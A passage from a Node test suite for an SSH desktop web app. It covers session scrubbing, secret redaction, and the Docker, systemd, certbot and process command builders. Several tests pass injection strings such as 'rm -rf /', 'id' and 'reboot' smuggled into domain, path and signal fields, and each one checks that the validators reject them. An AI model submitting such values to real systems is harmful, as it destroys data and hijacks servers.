import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import { build } from 'esbuild';

const tempOutDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sshdesktop-fe-test-'));
const outFile = path.join(tempOutDir, 'tauri-bridge.mjs');
const secUtilsOutFile = path.join(tempOutDir, 'security-utils.mjs');
const dockerSvcOutFile = path.join(tempOutDir, 'docker-service.mjs');
const certbotOutFile = path.join(tempOutDir, 'certbot-service.mjs');
const serviceUtilsOutFile = path.join(tempOutDir, 'service-utils.mjs');
const monitorUtilsOutFile = path.join(tempOutDir, 'monitor-utils.mjs');
const processUtilsOutFile = path.join(tempOutDir, 'process-utils.mjs');
const apiUtilsOutFile = path.join(tempOutDir, 'api-utils.mjs');
const browserGatewayOutFile = path.join(tempOutDir, 'browser-gateway.mjs');
const cronUtilsOutFile = path.join(tempOutDir, 'cron-utils.mjs');
const firewallUtilsOutFile = path.join(tempOutDir, 'firewall-utils.mjs');
const packageUtilsOutFile = path.join(tempOutDir, 'package-utils.mjs');
const networkUtilsOutFile = path.join(tempOutDir, 'network-utils.mjs');
const diskUtilsOutFile = path.join(tempOutDir, 'disk-utils.mjs');
const logsUtilsOutFile = path.join(tempOutDir, 'logs-utils.mjs');
const envUtilsOutFile = path.join(tempOutDir, 'env-utils.mjs');
const securityAuditUtilsOutFile = path.join(tempOutDir, 'security-audit-utils.mjs');
const settingsUtilsOutFile = path.join(tempOutDir, 'settings-utils.mjs');
const desktopUtilsOutFile = path.join(tempOutDir, 'desktop-utils.mjs');
const dbUtilsOutFile = path.join(tempOutDir, 'database-utils.mjs');
const dockUtilsOutFile = path.join(tempOutDir, 'dock-utils.mjs');
const notesUtilsOutFile = path.join(tempOutDir, 'notes-utils.mjs');
const windowLayoutUtilsOutFile = path.join(tempOutDir, 'window-layout-utils.mjs');
const alertUtilsOutFile = path.join(tempOutDir, 'alert-utils.mjs');
const editorTreeUtilsOutFile = path.join(tempOutDir, 'editor-tree-utils.mjs');

await build({
  entryPoints: [path.resolve('src/apps/editor/editor-tree-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: editorTreeUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/components/alert-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: alertUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/shell/window-layout-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: windowLayoutUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/notes/notes-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: notesUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/shell/dock-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: dockUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/database/database-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: dbUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/shell/desktop-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: desktopUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/settings/settings-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: settingsUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/security/security-audit-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: securityAuditUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/env/env-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: envUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/logs/logs-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: logsUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/disk/disk-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: diskUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/network/network-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: networkUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/packages/package-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: packageUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/firewall/firewall-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: firewallUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/cron/cron-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: cronUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/browser/utils/sshHttpGateway.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: browserGatewayOutFile,
  external: ['@tauri-apps/*'],
  plugins: [
    {
      name: 'stub-tauri',
      setup(b) {
        b.onResolve({ filter: /^@tauri-apps\// }, (args) => ({
          path: args.path,
          namespace: 'tauri-stub',
        }));
        b.onLoad({ filter: /.*/, namespace: 'tauri-stub' }, () => ({
          contents: 'export const invoke = async () => ({ exit_code: 0, stdout: "", stderr: "" });',
          loader: 'js',
        }));
      },
    },
  ],
});

await build({
  entryPoints: [path.resolve('src/apps/api/api-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: apiUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/processes/process-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: processUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/monitor/monitor-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: monitorUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/services/service-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: serviceUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/apps/ssl/certbot-service.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: certbotOutFile,
  external: ['@tauri-apps/*'],
  plugins: [
    {
      name: 'stub-tauri',
      setup(b) {
        b.onResolve({ filter: /^@tauri-apps\// }, (args) => ({
          path: args.path,
          namespace: 'tauri-stub',
        }));
        b.onLoad({ filter: /.*/, namespace: 'tauri-stub' }, () => ({
          contents: 'export const invoke = async () => ({ exit_code: 0, stdout: "", stderr: "" }); export const open = async () => {}; export const save = async () => null;',
          loader: 'js',
        }));
      },
    },
  ],
});

await build({
  entryPoints: [path.resolve('src/apps/docker/docker-service.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: dockerSvcOutFile,
});

await build({
  entryPoints: [path.resolve('src/lib/security-utils.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: secUtilsOutFile,
});

await build({
  entryPoints: [path.resolve('src/lib/tauri-bridge.ts')],
  bundle: true,
  format: 'esm',
  platform: 'browser',
  outfile: outFile,
  external: ['@tauri-apps/*'],
  plugins: [
    {
      name: 'stub-tauri',
      setup(b) {
        b.onResolve({ filter: /^@tauri-apps\// }, (args) => ({
          path: args.path,
          namespace: 'tauri-stub',
        }));
        b.onLoad({ filter: /.*/, namespace: 'tauri-stub' }, () => ({
          contents: 'export const invoke = async () => { throw new Error("stub"); }; export const open = async () => {}; export const save = async () => null;',
          loader: 'js',
        }));
      },
    },
  ],
});

function createStorageMock() {
  const store = new Map();
  return {
    getItem: (k) => (store.has(k) ? store.get(k) : null),
    setItem: (k, v) => { store.set(String(k), String(v)); },
    removeItem: (k) => { store.delete(String(k)); },
    clear: () => { store.clear(); },
  };
}

const mockLocalStorage = createStorageMock();
const mockSessionStorage = createStorageMock();
globalThis.localStorage = mockLocalStorage;
globalThis.sessionStorage = mockSessionStorage;
const dispatchedEvents = [];
globalThis.window = {
  location: { origin: 'http://localhost:9000', protocol: 'http:' },
  dispatchEvent: (event) => {
    dispatchedEvents.push(event);
    return true;
  },
  CustomEvent: class CustomEvent { constructor(name, opts) { this.type = name; this.detail = opts?.detail; } },
};
globalThis.CustomEvent = globalThis.window.CustomEvent;

const bridge = await import(pathToFileURL(outFile).href);
const secUtils = await import(pathToFileURL(secUtilsOutFile).href);
const dockerSvc = await import(pathToFileURL(dockerSvcOutFile).href);
const certbotSvc = await import(pathToFileURL(certbotOutFile).href);
const serviceUtils = await import(pathToFileURL(serviceUtilsOutFile).href);
const monitorUtils = await import(pathToFileURL(monitorUtilsOutFile).href);
const processUtils = await import(pathToFileURL(processUtilsOutFile).href);
const apiUtils = await import(pathToFileURL(apiUtilsOutFile).href);
const browserGateway = await import(pathToFileURL(browserGatewayOutFile).href);
const cronUtils = await import(pathToFileURL(cronUtilsOutFile).href);
const firewallUtils = await import(pathToFileURL(firewallUtilsOutFile).href);
const packageUtils = await import(pathToFileURL(packageUtilsOutFile).href);
const networkUtils = await import(pathToFileURL(networkUtilsOutFile).href);
const diskUtils = await import(pathToFileURL(diskUtilsOutFile).href);
const logsUtils = await import(pathToFileURL(logsUtilsOutFile).href);
const envUtils = await import(pathToFileURL(envUtilsOutFile).href);
const secAuditUtils = await import(pathToFileURL(securityAuditUtilsOutFile).href);
const settingsUtils = await import(pathToFileURL(settingsUtilsOutFile).href);
const desktopUtils = await import(pathToFileURL(desktopUtilsOutFile).href);
const dbUtils = await import(pathToFileURL(dbUtilsOutFile).href);
const dockUtils = await import(pathToFileURL(dockUtilsOutFile).href);
const notesUtils = await import(pathToFileURL(notesUtilsOutFile).href);
const layoutUtils = await import(pathToFileURL(windowLayoutUtilsOutFile).href);
const alertUtils = await import(pathToFileURL(alertUtilsOutFile).href);
const editorTreeUtils = await import(pathToFileURL(editorTreeUtilsOutFile).href);

test('getStoredSession scrubs legacy bearer tokens and expired sessions from storage', () => {
  mockLocalStorage.clear();
  mockSessionStorage.clear();
  const futureExpiry = Date.now() + 60_000;
  mockLocalStorage.setItem(
    bridge.AUTH_STORAGE_KEY,
    JSON.stringify({ username: 'admin', token: 'leaked-token-should-be-removed', expiresAt: futureExpiry }),
  );
  mockLocalStorage.setItem(bridge.LEGACY_AUTH_STORAGE_KEY, '{"token":"old"}');

  const session = bridge.getStoredSession();
  assert.equal(session?.username, 'admin');
  assert.equal(session?.token, undefined);

  const persisted = JSON.parse(mockLocalStorage.getItem(bridge.AUTH_STORAGE_KEY));
  assert.equal('token' in persisted, false);
  assert.equal(mockLocalStorage.getItem(bridge.LEGACY_AUTH_STORAGE_KEY), null);

  // Expired session is purged automatically
  mockLocalStorage.setItem(
    bridge.AUTH_STORAGE_KEY,
    JSON.stringify({ username: 'admin', expiresAt: Date.now() - 1000 }),
  );
  assert.equal(bridge.getStoredSession(), null);
  assert.equal(mockLocalStorage.getItem(bridge.AUTH_STORAGE_KEY), null);
});

test('getProxiedBrowserUrl builds proxy URLs cleanly and preserves special URLs', () => {
  assert.equal(bridge.getProxiedBrowserUrl('about:blank', 'srv-1'), 'about:blank');
  assert.equal(bridge.getProxiedBrowserUrl('about:newtab', 'srv-1'), 'about:newtab');
  assert.equal(
    bridge.getProxiedBrowserUrl('http://127.0.0.1:8080/admin?tab=1#top', 'srv 1'),
    '/api/browser/proxy?url=http%3A%2F%2F127.0.0.1%3A8080%2Fadmin%3Ftab%3D1%23top&connId=srv%201',
  );
  assert.equal(
    bridge.getProxiedBrowserUrl('localhost:3000', 'default'),
    '/api/browser/proxy?url=http%3A%2F%2Flocalhost%3A3000&connId=default',
  );
});

test('authLogin sends CSRF X-Requested-With header and TOTP code to /api/invoke', async () => {
  let capturedUrl = null;
  let capturedHeaders = null;
  let capturedBody = null;
  globalThis.fetch = async (url, init) => {
    capturedUrl = url;
    capturedHeaders = init.headers;
    capturedBody = JSON.parse(init.body);
    const payload = {
      result: { success: true, must_change_password: false, username: 'admin', mfa_required: false },
    };
    return {
      ok: true,
      status: 200,
      text: async () => JSON.stringify(payload),
      json: async () => payload,
    };
  };

  const res = await bridge.authLogin('admin', 'StrongPassword!123', '287082');
  assert.equal(capturedUrl, '/api/invoke');
  assert.equal(capturedHeaders['X-Requested-With'], 'SSHDesktop');
  assert.equal(capturedBody.cmd, 'auth_login');
  assert.equal(capturedBody.args.totpCode, '287082');
  assert.equal(res.success, true);
});

test('sshLaunchPutty rejects explicitly in Web Mode with UNSUPPORTED_IN_WEB_MODE', async () => {
  const errPayload = { error: 'UNSUPPORTED_IN_WEB_MODE: PuTTY launch is native-only.' };
  globalThis.fetch = async () => ({
    ok: false,
    status: 501,
    text: async () => JSON.stringify(errPayload),
    json: async () => errPayload,
  });

  await assert.rejects(() => bridge.sshLaunchPutty('srv-1'), /UNSUPPORTED_IN_WEB_MODE/);
});

test('redactSensitiveLogText masks bearer tokens, AWS keys, DB passwords, and PEM keys', () => {
  const sample = [
    'GET /auth Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.abc.def',
    'aws key AKIAIOSFODNN7EXAMPLE connecting postgres://app:SuperSecret99@db.local:5432/prod',
    'login failed password=mysecretpass api_key: tok_12345',
  ].join('\n');
  const redacted = secUtils.redactSensitiveLogText(sample);
  assert.equal(redacted.includes('eyJhbGci'), false);
  assert.equal(redacted.includes('AKIAIOSFODNN7EXAMPLE'), false);
  assert.equal(redacted.includes('SuperSecret99'), false);
  assert.equal(redacted.includes('mysecretpass'), false);
  assert.equal(redacted.includes('tok_12345'), false);
  assert.match(redacted, /Bearer \[REDACTED\]/);
  assert.match(redacted, /\[REDACTED_AWS_KEY\]/);
});

test('isSensitiveEnvKey, clampRequestTimeoutSeconds, and sanitizeApiBundleForExport enforce safe boundaries', () => {
  assert.equal(secUtils.isSensitiveEnvKey('DATABASE_PASSWORD'), true);
  assert.equal(secUtils.isSensitiveEnvKey('STRIPE_SECRET_KEY'), true);
  assert.equal(secUtils.isSensitiveEnvKey('PATH'), false);

  assert.equal(secUtils.clampRequestTimeoutSeconds(999), 120);
  assert.equal(secUtils.clampRequestTimeoutSeconds(-5, 30), 30);
  assert.equal(secUtils.clampRequestTimeoutSeconds(15), 15);

  const bundle = secUtils.sanitizeApiBundleForExport(
    [
      {
        id: 'c1',
        name: 'Prod API',
        requests: [
          {
            name: 'Login',
            headers: [
              { key: 'Authorization', value: 'Bearer live-secret-jwt' },
              { key: 'Accept', value: 'application/json' },
            ],
            auth: { type: 'bearer', bearerToken: 'live-secret-jwt', basicPass: 'pw', apiKeyValue: 'k' },
          },
        ],
      },
    ],
    [{ id: 'e1', name: 'Prod', variables: [{ key: 'API_TOKEN', value: 'secret-99' }, { key: 'HOST', value: 'api.local' }] }],
  );
  assert.equal(bundle.collections[0].requests[0].headers[0].value, '[REDACTED_SECRET]');
  assert.equal(bundle.collections[0].requests[0].headers[1].value, 'application/json');
  assert.equal(bundle.collections[0].requests[0].auth.bearerToken, '[REDACTED_SECRET]');
  assert.equal(bundle.environments[0].variables[0].value, '[REDACTED_SECRET]');
  assert.equal(bundle.environments[0].variables[1].value, 'api.local');
});

test('buildDockerRunCommand validates limits and quotes arguments safely', () => {
  const cmd = dockerSvc.buildDockerRunCommand({
    image: 'nginx:alpine',
    name: 'web-1',
    restart: 'unless-stopped',
    memoryLimit: '512m',
    cpuLimit: '1.5',
    pidsLimit: '256',
    ports: '8080:80',
  });
  assert.match(cmd, /--memory '512m'/);
  assert.match(cmd, /--cpus '1\.5'/);
  assert.match(cmd, /--pids-limit '256'/);
  assert.throws(() => dockerSvc.buildDockerRunCommand({ image: 'nginx', name: 'bad;id' }), /Invalid container name/);
  assert.throws(() => dockerSvc.buildDockerRunCommand({ image: 'nginx', memoryLimit: '512m;id' }), /Invalid memory limit/);
});

test('certbot-service validates domain names and email addresses and rejects command injection payloads', async () => {
  await assert.rejects(
    () => certbotSvc.issueCertificate('conn-1', {
      domains: 'example.com"; rm -rf /; echo "',
      email: 'admin@example.com',
      plugin: 'standalone',
      redirectHttps: true,
      dryRun: false,
    }),
    /Invalid domain name/
  );

  await assert.rejects(
    () => certbotSvc.issueCertificate('conn-1', {
      domains: 'example.com',
      email: 'admin@example.com"; id; echo "',
      plugin: 'standalone',
      redirectHttps: true,
      dryRun: false,
    }),
    /Invalid email address/
  );

  await assert.rejects(
    () => certbotSvc.generateSelfSignedCertificate('conn-1', {
      outputDir: '/tmp"; rm -rf /; echo "',
      domain: 'localhost',
      organization: 'Dev',
      country: 'US',
      validDays: 365,
    }),
    /Invalid output directory path/
  );

  await assert.rejects(
    () => certbotSvc.testSslDiagnostics('conn-1', 'example.com"; reboot; echo "'),
    /Invalid target domain/
  );

  await assert.rejects(
    () => certbotSvc.generateCertificateSigningRequest('conn-1', {
      outputDir: '/etc/ssl"; id; echo "',
      domain: 'example.com',
      organization: 'Corp',
      country: 'US',
      keyType: 'rsa',
      rsaKeySize: 2048,
    }),
    /Invalid output directory path/
  );

  await assert.rejects(
    () => certbotSvc.generateCertificateSigningRequest('conn-1', {
      outputDir: '/etc/ssl/certs',
      domain: 'example.com; rm -rf /',
      organization: 'Corp',
      country: 'US',
      keyType: 'rsa',
      rsaKeySize: 2048,
    }),
    /Invalid primary domain name/
  );

  const testCerts = [
    {
      id: 'certbot-example.com',
      name: 'example.com',
      domains: ['example.com', 'www.example.com'],
      expiryDate: '2026-12-31',
      daysRemaining: 45,
      status: 'valid',
      certPath: '/etc/letsencrypt/live/example.com/fullchain.pem',
      keyPath: '/etc/letsencrypt/live/example.com/privkey.pem',
      issuer: "Let's Encrypt Authority",
      serialNumber: '03ab12cd',
      keyType: 'ECDSA',
      isCertbot: true,
      autoRenewal: true,
    },
    {
      id: 'custom-internal',
      name: 'internal.corp',
      domains: ['internal.corp'],
      expiryDate: '2026-11-20',
      daysRemaining: 3,
      status: 'expiring_soon',
      certPath: '/etc/ssl/certs/internal.corp.crt',
      keyPath: '/etc/ssl/certs/internal.corp.key',
      issuer: 'Corp Internal CA, "High Security"',
      serialNumber: '998877',
      keyType: 'RSA',
      isCertbot: false,
      autoRenewal: false,
    },
  ];

  const csv = certbotSvc.exportCertificateInventoryCsv(testCerts, 'prod-srv-01');
  assert.ok(csv.includes('"Hostname","ID","Name","Domains"'));
  assert.ok(csv.includes('"prod-srv-01","certbot-example.com","example.com","example.com; www.example.com"'));
  assert.ok(csv.includes('"Corp Internal CA, ""High Security"""'));
  assert.ok(csv.includes('"Yes"'));
  assert.ok(csv.includes('"No"'));
});

test('handleBridgeErrorEvents dispatches security alert on untrusted host key', () => {
  dispatchedEvents.length = 0;
  const err = bridge.parseAppError('SECURITY ALERT: REMOTE HOST IDENTIFICATION HAS CHANGED!', 'ssh_connect');
  bridge.handleBridgeErrorEvents('ssh_connect', { connId: 'server-1' }, err);
  const alertEvent = dispatchedEvents.find((e) => e.type === 'sshdesktop-security-alert');
  assert.ok(alertEvent, 'Expected sshdesktop-security-alert event');
  assert.equal(alertEvent.detail.connId, 'server-1');
  assert.equal(alertEvent.detail.code, 'HOST_KEY_UNTRUSTED');
});

test('handleBridgeErrorEvents dispatches disconnect events on connection loss', () => {
  dispatchedEvents.length = 0;
  const err = bridge.parseAppError('Connection closed by remote host', 'ssh_exec');
  bridge.handleBridgeErrorEvents('ssh_exec', { connId: 'server-1' }, err);
  const dropEvent = dispatchedEvents.find((e) => e.type === 'sshdesktop-ssh-disconnected');
  assert.ok(dropEvent, 'Expected sshdesktop-ssh-disconnected event');
  assert.equal(dropEvent.detail.connId, 'server-1');
});

test('terminalResize debounces identical dimension updates', async () => {
  let invokeCount = 0;
  globalThis.fetch = async () => {
    invokeCount++;
    return {
      ok: true,
      status: 200,
      json: async () => ({ result: null }),
      text: async () => JSON.stringify({ result: null }),
    };
  };

  await bridge.terminalResize('term-test-1', 24, 80);
  assert.equal(invokeCount, 1);
  // Re-invoking with identical dimensions should short-circuit and avoid redundant invoke
  await bridge.terminalResize('term-test-1', 24, 80);
  assert.equal(invokeCount, 1);
  // Different dimensions trigger invoke
  await bridge.terminalResize('term-test-1', 30, 100);
  assert.equal(invokeCount, 2);
  await bridge.terminalClose('term-test-1');
});

test('service-utils validates unit names, escapes POSIX arguments, and builds atomic unit commands', () => {
  assert.equal(serviceUtils.isValidServiceName('nginx'), true);
  assert.equal(serviceUtils.isValidServiceName('my-app.service'), true);
  assert.equal(serviceUtils.isValidServiceName('user@1000.service'), true);
  assert.equal(serviceUtils.isValidServiceName('bad;rm -rf /'), false);
  assert.equal(serviceUtils.isValidServiceName('../path/traversal'), false);
  assert.equal(serviceUtils.isValidServiceName('has space.service'), false);

  assert.equal(serviceUtils.normalizeServiceName('nginx'), 'nginx.service');
  assert.equal(serviceUtils.normalizeServiceName('nginx.service'), 'nginx.service');

  const createCmd = serviceUtils.buildCreateServiceCommand({
    serviceName: 'custom-worker',
    unitContent: '[Unit]\nDescription=Test\n',
    enable: true,
    start: true,
  });
  assert.match(createCmd, /systemctl daemon-reload/);
  assert.match(createCmd, /systemctl enable 'custom-worker\.service'/);
  assert.match(createCmd, /systemctl start 'custom-worker\.service'/);

  const killCmd = serviceUtils.buildKillServiceCommand('custom-worker', 'SIGKILL');
  assert.equal(killCmd, "sudo systemctl kill -s SIGKILL 'custom-worker.service'");

  const maskCmd = serviceUtils.buildMaskServiceCommand('custom-worker', true);
  assert.equal(maskCmd, "sudo systemctl mask 'custom-worker.service'");

  const deleteCmd = serviceUtils.buildDeleteServiceCommand('custom-worker');
  assert.match(deleteCmd, /systemctl stop 'custom-worker\.service'/);
  assert.match(deleteCmd, /systemctl daemon-reload/);
});

test('monitor-utils validates signals, protects critical system processes, computes hierarchy, and exports data', () => {
  // 1. Signal validation
  assert.equal(monitorUtils.isValidSignal('SIGTERM'), true);
  assert.equal(monitorUtils.isValidSignal('sigkill'), true);
  assert.equal(monitorUtils.isValidSignal('SIGSTOP'), true);
  assert.equal(monitorUtils.isValidSignal('SIGCONT'), true);
  assert.equal(monitorUtils.isValidSignal('SIGHUP'), true);
  assert.equal(monitorUtils.isValidSignal('INVALID_SIG'), false);
  assert.equal(monitorUtils.isValidSignal('; rm -rf /'), false);

  // 2. Critical process protection
  assert.equal(monitorUtils.isCriticalSystemProcess(1, 'systemd'), true);
  assert.equal(monitorUtils.isCriticalSystemProcess(2, 'kthreadd'), true);
  assert.equal(monitorUtils.isCriticalSystemProcess(1045, 'sshd'), true);
  assert.equal(monitorUtils.isCriticalSystemProcess(9999, 'nginx'), false);
  assert.equal(monitorUtils.isCriticalSystemProcess(8888, 'node'), false);

  // 3. Process fixtures
  const procs = [
    {
      pid: 1,
      ppid: 0,
      name: 'systemd',
      user: 'root',
      cpu: 0.2,
      mem: 0.5,
      vsz: '160 MB',
      rss: '12 MB',
      status: 'S',
      command: '/sbin/init',
      cpuTime: '00:01:23',
      threads: 1,
      energyImpact: 0.3,
      diskRead: 0,
      diskWrite: 0,
      netSent: 0,
      netRcvd: 0,
    },
    {
      pid: 100,
      ppid: 1,
      name: 'docker',
      user: 'root',
      cpu: 6.5,
      mem: 8.0,
      vsz: '800 MB',
      rss: '120 MB',
      status: 'S',
      command: '/usr/bin/dockerd',
      cpuTime: '00:05:40',
      threads: 14,
      energyImpact: 9.7,
      diskRead: 1.2,
      diskWrite: 0.8,
      netSent: 0.2,
      netRcvd: 0.5,
    },
    {
      pid: 200,
      ppid: 100,
      name: 'node-worker',
      user: 'nodeapp',
      cpu: 1.5,
      mem: 2.5,
      vsz: '400 MB',
      rss: '60 MB',
      status: 'R',
      command: 'node /app/server.js',
      cpuTime: '00:02:10',
      threads: 8,
      energyImpact: 2.2,
      diskRead: 0.4,
      diskWrite: 0.2,
      netSent: 0.1,
      netRcvd: 0.3,
    },
  ];

  // 4. Category filtering
  const allFiltered = monitorUtils.filterProcesses(procs, '', 'all');
  assert.equal(allFiltered.length, 3);

  const rootFiltered = monitorUtils.filterProcesses(procs, '', 'root');
  assert.equal(rootFiltered.length, 2);

  const highCpuFiltered = monitorUtils.filterProcesses(procs, '', 'high-cpu');
  assert.equal(highCpuFiltered.length, 1);
  assert.equal(highCpuFiltered[0].pid, 100);

  const searchFiltered = monitorUtils.filterProcesses(procs, 'worker', 'all');
  assert.equal(searchFiltered.length, 1);
  assert.equal(searchFiltered[0].pid, 200);

  // 5. Hierarchy tree building
  const expanded = new Set([1, 100]);
  const tree = monitorUtils.buildProcessTree(procs, expanded, '');
  assert.equal(tree.length, 3);
  assert.equal(tree[0].pid, 1);
  assert.equal(tree[0].depth, 0);
  assert.equal(tree[1].pid, 100);
  assert.equal(tree[1].depth, 1);
  assert.equal(tree[2].pid, 200);
  assert.equal(tree[2].depth, 2);
  // Aggregate subtree CPU on root: 0.2 + 6.5 + 1.5 = 8.2
  assert.equal(tree[0].totalSubtreeCpu, 8.2);

  // When parent (100) is collapsed, child (200) should be hidden
  const collapsedTree = monitorUtils.buildProcessTree(procs, new Set([1]), '');
  assert.equal(collapsedTree.length, 2);

  // 6. CSV & JSON snapshot export
  const csv = monitorUtils.exportProcessesCsv(procs, 'prod-web-01');
  assert.match(csv, /# SSH Desktop Activity Monitor Export/);
  assert.match(csv, /PID,PPID,Name,User,CPU_Percent/);
  assert.match(csv, /100,1,"?docker"?,"?root"?,6\.5/);

  const jsonStr = monitorUtils.exportSystemSnapshotJson(
    { hostname: 'prod-01', cpuPercent: 12, ramPercent: 45, uptime: '3d 4h' },
    procs,
    [{ mount_point: '/', filesystem: 'ext4', total: 1000, used: 400, available: 600, percent: 40 }],
    [{ name: 'eth0', ip: '10.0.0.1', mac: '00:11:22', rx_bytes: 5000, tx_bytes: 2000 }]
  );
  const parsed = JSON.parse(jsonStr);
  assert.equal(parsed.system.hostname, 'prod-01');
  assert.equal(parsed.topProcesses.length, 3);

  // 7. Throughput formatting
  assert.equal(monitorUtils.formatThroughput(0), '0 KB/s');
  assert.equal(monitorUtils.formatThroughput(512), '512 KB/s');
  assert.equal(monitorUtils.formatThroughput(2048), '2.0 MB/s');
  assert.equal(monitorUtils.formatThroughput(2097152), '2.00 GB/s');
});

test('process-utils validates signals, builds safe commands, parses inspector output, and builds process hierarchy', () => {
  // 1. Signal validation & normalization
  assert.equal(processUtils.normalizeSignal('SIGTERM'), 'TERM');
  assert.equal(processUtils.normalizeSignal('kill'), 'KILL');
  assert.equal(processUtils.normalizeSignal('HUP'), 'HUP');
  assert.equal(processUtils.isValidSignal('SIGTERM'), true);
  assert.equal(processUtils.isValidSignal('KILL'), true);
  assert.equal(processUtils.isValidSignal('STOP'), true);
  assert.equal(processUtils.isValidSignal('CONT'), true);
  assert.equal(processUtils.isValidSignal('INVALID_SIG'), false);
  assert.equal(processUtils.isValidSignal('TERM; rm -rf /'), false);

  // 2. PID validation
  assert.equal(processUtils.isValidPid(1), true);
  assert.equal(processUtils.isValidPid(65535), true);
  assert.equal(processUtils.isValidPid(0), false);
  assert.equal(processUtils.isValidPid(-10), false);
  assert.equal(processUtils.isValidPid(NaN), false);
  assert.equal(processUtils.isValidPid('123'), false);

  // 3. Command builders
  const inspectCmd = processUtils.buildInspectCommand(1234);
  assert.match(inspectCmd, /ps -o ppid=,nlwp=,nice= -p 1234/);
  assert.match(inspectCmd, /\/proc\/1234\/fd/);
  assert.throws(() => processUtils.buildInspectCommand(-1), /Invalid process ID/);

  const sigCmd = processUtils.buildSignalCommand(5678, 'SIGTERM');
  assert.equal(sigCmd, 'kill -TERM 5678');
  assert.throws(() => processUtils.buildSignalCommand(5678, 'EVIL'), /Unsupported or invalid signal/);

  // 4. Critical system process detection
  assert.equal(processUtils.isCriticalSystemProcess(1, 'systemd'), true);
  assert.equal(processUtils.isCriticalSystemProcess(2, 'kthreadd'), true);
  assert.equal(processUtils.isCriticalSystemProcess(101, 'sshd'), true);
  assert.equal(processUtils.isCriticalSystemProcess(202, 'python'), false);

  // 5. Inspector output parser
  const sampleStdout = `  1  16  -2\n1 -> /dev/null\n2 -> socket:[12345]\n3 -> /var/log/app.log\nepoll_wait\n[<0>] epoll_wait+0x12/0x20\n[<0>] do_epoll_wait+0x34/0x50`;
  const parsed = processUtils.parseInspectorOutput(sampleStdout);
  assert.equal(parsed.ppid, 1);
  assert.equal(parsed.threads, 16);
  assert.equal(parsed.nice, -2);
  assert.equal(parsed.openFiles.length, 3);
  assert.match(parsed.openFiles[0], /1 -> \/dev\/null/);
  assert.match(parsed.sampleStack, /epoll_wait/);

  // 6. Process hierarchy building
  const procs = [
    { pid: 1, ppid: 0, user: 'root', cpu: 0.1, mem: 0.5, vsz: '100M', rss: '10M', stat: 'S', start: '10:00', command: '/sbin/init', name: 'init' },
    { pid: 50, ppid: 1, user: 'root', cpu: 4.0, mem: 2.0, vsz: '300M', rss: '30M', stat: 'S', start: '10:01', command: '/usr/sbin/nginx -g daemon off;', name: 'nginx' },
    { pid: 51, ppid: 50, user: 'www-data', cpu: 2.5, mem: 1.5, vsz: '150M', rss: '20M', stat: 'S', start: '10:01', command: 'nginx: worker process', name: 'nginx' },
  ];

  const expanded = new Set([1, 50]);
  const hierarchy = processUtils.buildProcessHierarchy(procs, expanded, '', 'all', 'www-data');
  assert.equal(hierarchy.length, 3);
  assert.equal(hierarchy[0].pid, 1);
  assert.equal(hierarchy[0].depth, 0);
  assert.equal(hierarchy[1].pid, 50);
  assert.equal(hierarchy[1].depth, 1);
  assert.equal(hierarchy[2].pid, 51);
  assert.equal(hierarchy[2].depth, 2);

  // When parent (50) is collapsed, child (51) is hidden
  const collapsedHierarchy = processUtils.buildProcessHierarchy(procs, new Set([1]), '', 'all', 'www-data');
  assert.equal(collapsedHierarchy.length, 2);

  // Search auto-expansion
  const searchHierarchy = processUtils.buildProcessHierarchy(procs, new Set(), 'worker', 'all', 'www-data');
